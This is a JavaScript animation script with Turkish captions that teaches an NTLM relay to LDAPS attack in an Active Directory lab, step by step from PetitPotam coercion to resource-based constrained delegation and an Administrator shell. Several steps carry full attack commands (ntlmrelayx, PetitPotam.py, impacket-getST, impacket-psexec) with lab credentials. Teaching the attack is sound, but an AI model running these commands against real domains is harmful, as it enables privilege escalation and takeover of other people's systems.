/* NTLM Relay to LDAP akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, el, op, pos, fade, alongPath, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc } = h;

  const Z = [
    {
      title: "Durum",
      hl: [[1]],
      rows: [
        [["elde         ", "t-m"], "jdoe (parola: Winter2025!)"],
        [["DC01 LDAP    ", "t-m"], ["signing zorunlu değil", "t-a"]],
        [["DC01 LDAPS   ", "t-m"], "channel binding kapalı"],
        [["SRV01        ", "t-m"], "WebClient çalışıyor"],
        [],
        [["hedef        ", "t-m"], "SRV01'e Administrator olarak erişim"],
      ],
    },
    {
      title: "Relay · attacker.corp.local",
      hl: [[1]],
      rows: [
        [["dinle   ", "t-m"], "HTTP 80"],
        [["hedef   ", "t-m"], ["ldaps://dc01.corp.local", "t-a"]],
        [["eylem   ", "t-m"], "computer account ekle, RBCD yaz"],
        [],
        [["Gelen NTLM kimliği DC01'e aktarılacak.", "t-m"]],
      ],
    },
    {
      title: "Coercion · SRV01",
      hl: [[5]],
      rows: [
        [["MS-EFSR    ", "t-bold"], "EfsRpcOpenFileRaw"],
        ["           yol = \\\\attacker@80\\x"],
        [],
        [["SRV01  ", "t-m"], "WebDAV (HTTP) ile NTLM gönderir"],
        [["relay  ", "t-m"], "kimliği DC01'e LDAPS ile aktarır"],
        [["LDAPS      ", "t-bold"], "SRV01$ olarak giriş ", ["✓", "t-ok"]],
      ],
    },
    {
      title: "LDAPS · DC01:636",
      hl: [[3]],
      rows: [
        [["add     ", "t-bold"], "KXPLQWEM$ (yeni computer account)"],
        [["modify  ", "t-bold"], "CN=SRV01,CN=Computers,DC=corp,DC=local"],
        [["  msDS-AllowedToActOnBehalfOfOtherIdentity", "t-a"]],
        ["    = KXPLQWEM$'ın SID'i"],
        [],
        [["izin    ", "t-m"], "SRV01$ kendi attribute'unu yazar ", ["✓", "t-ok"]],
      ],
    },
    {
      title: "S4U · DC01:88",
      hl: [[3]],
      rows: [
        [["1  ", "t-m"], ["S4U2Self   ", "t-bold"], "Administrator → KXPLQWEM$"],
        [["2  ", "t-m"], ["S4U2Proxy  ", "t-bold"], "hedef cifs/srv01.corp.local"],
        [],
        [["KDC  ", "t-m"], "SRV01$ KXPLQWEM$'a güveniyor mu? ", ["✓", "t-ok"]],
        [["TGS-REP    ", "t-bold"], "Administrator → cifs/srv01"],
        [["           SRV01$ key'iyle şifreli", "t-m"]],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["ticket  ", "t-m"], "Administrator → cifs/srv01"],
        [["$ ", "t-m"], "impacket-psexec -k -no-pass srv01.corp.local"],
        [["C:\\> ", "t-m"], "whoami"],
        [["nt authority\\system", "t-ok t-bold"]],
        [],
        [["SRV01'e kendi kimliğiyle RBCD yazıldı.", "t-m"]],
      ],
    },
  ];

  const ATT = { x: 150, y: 196 };
  const DC = { x: 600, y: 196 };
  const SRV = { x: 850, y: 196 };
  const ATTR = { x: 850, y: 290 };
  const SLOT = [{ x: 112, y: 404 }, { x: 240, y: 409 }, { x: 368, y: 409 }];
  const L = { req: $("lane-req"), res: $("lane-res"), req2: $("lane2-req"), res2: $("lane2-res") };
  const P0 = (path) => path.getPointAtLength(0);
  const P1 = (path) => path.getPointAtLength(path.getTotalLength());

  const S = {
    att: $("n-att"), dc: $("n-dc"), srv: $("n-srv"), lanes: $("lanes"), lanes2: $("lanes2"),
    laneLabel: $("lane-label"), lane2Label: $("lane2-label"),
    loot: [$("loot-comp"), $("loot-self"), $("loot-proxy")], attr: $("srv-attr"),
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), srvOk: $("srv-ok"),
  };
  const LOGIN = "Administrator olarak SRV01'e giriş";

  function reset() {
    [S.att, S.dc, S.srv, S.lanes, S.lanes2, ...S.loot, S.attr, S.arcG, S.srvOk].forEach((n) => op(n, 0));
    S.srvOk.style.transform = "";
    S.arcLabel.textContent = "";
    S.laneLabel.textContent = ""; S.lane2Label.textContent = "";
    op(S.arcLabel, 1);
  }

  async function send(label) {
    const p = pill(label);
    await alongPath(p, L.req, 1000);
    p.remove();
    ring(DC);
  }

  async function back(node, slot, s0 = 0.75, s1 = 1) {
    pos(node, P0(L.res).x, P0(L.res).y, s0);
    op(node, 0);
    await fade(node, 1, 200);
    await alongPath(node, L.res, 1100, s0);
    await flyTo(node, P1(L.res), SLOT[slot], 700, { s0, s1, lift: 30 });
    node.remove();
    op(S.loot[slot], 1);
  }

  function laptop() {
    const g = el("g");
    el("use", { href: "#i-laptop", x: -30, y: -30, width: 60, height: 60 }, g);
    return g;
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: relay'e açık bir DC",
      body: "DC01'de LDAP signing ve LDAPS channel binding zorunlu değil. SRV01'de {{webclient|WebClient}} servisi çalışıyor, yani SRV01 HTTP üzerinden de kimlik doğrulayabilir. Elde yalnızca jdoe'nin parolası var; SRV01 üzerinde hiçbir yetki yok.",
      tech: "nxc ldap 10.0.0.10 -u jdoe -p 'Winter2025!' -M ldap-checker",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.srv, 1); op(S.lanes, 1); op(S.lanes2, 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.srv, 1, 500)),
          later(450, () => fade(S.lanes, 1, 600)),
          later(600, () => fade(S.lanes2, 1, 600)),
        ]);
        fade(r.hl[1], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "Relay",
      title: "Saldırgan relay dinleyicisini başlatır",
      body: "WebClient kimlik bilgisini yalnızca intranet adlarına gönderdiği için önce attacker.corp.local adına bir DNS kaydı eklenir. Sonra HTTP'yi dinleyen ve gelen kimliği DC01'in LDAPS servisine aktaracak bir {{relay|relay}} başlatılır.",
      tech: "impacket-ntlmrelayx -t ldaps://10.0.0.10 --delegate-access --no-smb-server",
      final() {
        S.laneLabel.textContent = "LDAPS · 636";
        renderZoom(Z[1]);
      },
      async play() {
        S.laneLabel.textContent = "LDAPS · 636";
        const r = renderZoom(Z[1], true);
        ring(ATT);
        await wait(300);
        ring(ATT);
        fade(r.hl[1], 1, 300);
        await reveal(r, 180);
      },
    },
    {
      short: "Coercion",
      title: "SRV01 coerce edilir, kimliği DC01'e relay edilir",
      body: "SRV01, PetitPotam ile {{coerce|coerce}} edilir. Yola @80 eklendiği için SRV01 SMB yerine WebDAV, yani HTTP ile bağlanır. Relay bu NTLM kimliğini DC01'e aktarır ve LDAPS'te SRV01$ olarak oturum açar.",
      tech: "python3 PetitPotam.py -u jdoe -p 'Winter2025!' -d corp.local attacker@80/x 10.0.0.21",
      final() {
        S.laneLabel.textContent = "LDAPS · 636";
        S.lane2Label.textContent = "MS-EFSR → WebDAV · 80";
        renderZoom(Z[2]);
      },
      async play() {
        S.laneLabel.textContent = "LDAPS · 636";
        S.lane2Label.textContent = "MS-EFSR → WebDAV · 80";
        const r = renderZoom(Z[2], true);
        reveal(r.slice(0, 2), 180);
        const p = pill("PetitPotam");
        await alongPath(p, L.req2, 1200);
        p.remove();
        ring(SRV);
        await wait(250);
        const n = pill("HTTP · NTLM · SRV01$");
        n.classList.add("err");
        pos(n, P0(L.res2).x, P0(L.res2).y);
        fade(r[3], 1, 300);
        await alongPath(n, L.res2, 1200);
        ring(ATT);
        fade(r[4], 1, 300);
        await flyTo(n, P1(L.res2), P0(L.req), 300, { lift: 0 });
        await alongPath(n, L.req, 1000);
        n.remove();
        ring(DC);
        fade(r.hl[5], 1, 300);
        await fade(r[5], 1, 300);
      },
    },
    {
      short: "RBCD",
      title: "SRV01$ oturumuyla RBCD yazılır",
      body: "ntlmrelayx, SRV01$'ın oturumuyla önce KXPLQWEM$ adında yeni bir computer account ekler ve parolasını kendisi belirler. Sonra SRV01$'ın {{rbcdattr|msDS-AllowedToActOnBehalfOfOtherIdentity}} attribute'una bu hesabı yazar. Computer account'lar bu attribute'u kendi object'lerinde değiştirebilir.",
      final() {
        S.laneLabel.textContent = "LDAPS · 636";
        op(S.loot[0], 1); op(S.attr, 1);
        renderZoom(Z[3]);
      },
      async play() {
        S.laneLabel.textContent = "LDAPS · 636";
        const r = renderZoom(Z[3], true);
        fade(r[0], 1, 300);
        ring(DC);
        await wait(300);
        await back(laptop(), 0, 0.8, 1);
        reveal(r.slice(1, 4), 200);
        fade(r.hl[3], 1, 300);
        const p = pill("KXPLQWEM$");
        p.classList.add("err");
        pos(p, DC.x, DC.y);
        await flyTo(p, DC, ATTR, 900, { lift: 50 });
        p.remove();
        op(S.attr, 1);
        ring(SRV);
        await reveal(r.slice(4), 220);
      },
    },
    {
      short: "S4U",
      title: "Administrator adına SRV01 ticket'ı",
      body: "KXPLQWEM$ ile önce {{s4u2self|S4U2Self}}, sonra {{s4u2proxy|S4U2Proxy}} yapılır. KDC SRV01$'ın attribute'una bakar, KXPLQWEM$ listede olduğu için Administrator adına cifs/srv01 ticket'ı verir. Bu kısım RBCD notundaki adımlarla aynıdır.",
      tech: "impacket-getST -spn cifs/srv01.corp.local -impersonate Administrator -dc-ip 10.0.0.10 'corp.local/KXPLQWEM$':'k2Lm9xQ4vR7pT8wZ'",
      final() {
        S.laneLabel.textContent = "Kerberos · 88";
        op(S.loot[1], 1); op(S.loot[2], 1);
        renderZoom(Z[4]);
      },
      async play() {
        S.laneLabel.textContent = "Kerberos · 88";
        const r = renderZoom(Z[4], true);
        fade(r[0], 1, 300);
        await send("S4U2Self");
        await wait(300);
        await back(ticket("c-acc"), 1);
        fade(r[1], 1, 300);
        await send("S4U2Proxy");
        ring(SRV);
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2), 220);
        await back(ticket("c-acc"), 2);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "Ticket saldırganın oturumuna yüklenir ve SRV01'e Administrator olarak bağlanılır. Başlangıçta SRV01 üzerinde hiçbir yetki yoktu; SRV01'in kendi kimliği ona karşı kullanıldı.",
      tech: "KRB5CCNAME=Administrator@cifs_srv01.corp.local@CORP.LOCAL.ccache impacket-psexec -k -no-pass srv01.corp.local",
      final() {
        op(S.lanes, 0); op(S.lanes2, 0);
        op(S.arcG, 1); op(S.srvOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[5]);
      },
      async play() {
        const r = renderZoom(Z[5], true);
        fade(S.lanes, 0, 400);
        fade(S.lanes2, 0, 400);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(SRV, "ok");
        await pop(S.srvOk);
        fade(r.hl[3], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
